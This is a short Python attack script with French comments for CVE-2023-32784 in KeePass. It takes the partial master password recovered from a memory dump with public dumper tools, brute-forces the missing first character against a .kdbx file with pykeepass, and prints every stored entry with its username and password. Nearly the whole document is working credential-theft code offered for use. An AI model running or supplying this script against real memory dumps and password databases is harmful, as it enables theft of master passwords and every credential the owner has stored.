#!/usr/bin/env python3
"""
keepass_cve_2023_32784_recover.py

Contexte : dump mémoire (MiniDump .DMP) d'un processus KeePass
< 2.54. CVE-2023-32784 : le contrôle SecureTextBoxEx de KeePass traite chaque
caractère saisi individuellement, laissant des fragments du mot de passe
maître en clair dans le tas (heap). Le premier caractère est structurellement
irrécupérable (ambigu entre 2 candidats).

Étapes :
  1. git clone https://github.com/vdohney/keepass-password-dumper (ou le port
     Python https://github.com/z-jxy/keepass_dump) pour extraire le squelette
     partiel du mot de passe depuis le .DMP.
  2. Reconstituer les 1-2 premiers caractères ambigus par brute-force local
     (pas besoin de réseau : quelques dizaines de tentatives via pykeepass).

Usage:
    pip install pykeepass --break-system-packages
    python3 keepass_cve_2023_32784_recover.py Database.kdbx "{e,3}re_Is_My_Secret..."
"""
import string
import sys

from pykeepass import PyKeePass
from pykeepass.exceptions import CredentialsError


def brute_force_first_chars(kdbx_path: str, known_suffix: str, ambiguous_set=None):
    """
    known_suffix: la partie connue du mot de passe après le(s) caractère(s)
    ambigu(s) laissé(s) par l'exploit CVE-2023-32784 (ex: le 1er keystroke).
    ambiguous_set: itérable de candidats pour le caractère manquant
                   (par défaut: tout l'alphabet imprimable).
    """
    ambiguous_set = ambiguous_set or string.printable.strip()

    for first in ambiguous_set:
        candidate = f"{first}{known_suffix}"
        try:
            kp = PyKeePass(kdbx_path, password=candidate)
            print(f"[+] SUCCÈS ! Mot de passe maître : {candidate}")
            print("\n[+] Entrées de la base :")
            for entry in kp.entries:
                print(f"  - [{entry.group.name}] {entry.title} | "
                      f"user={entry.username} pass={entry.password}")
            return candidate
        except CredentialsError:
            continue
    print("[-] Aucun candidat n'a fonctionné avec ce jeu de caractères.")
    return None


if __name__ == "__main__":
    if len(sys.argv) != 3:
        print(f"Usage: {sys.argv[0]} <Database.kdbx> <suffixe_connu>", file=sys.stderr)
        print('Exemple: python3 script.py Database.kdbx "re_Is_My_V3ry_S3cr3t_P4ssw0rd2024!"',
              file=sys.stderr)
        sys.exit(1)

    brute_force_first_chars(sys.argv[1], sys.argv[2])
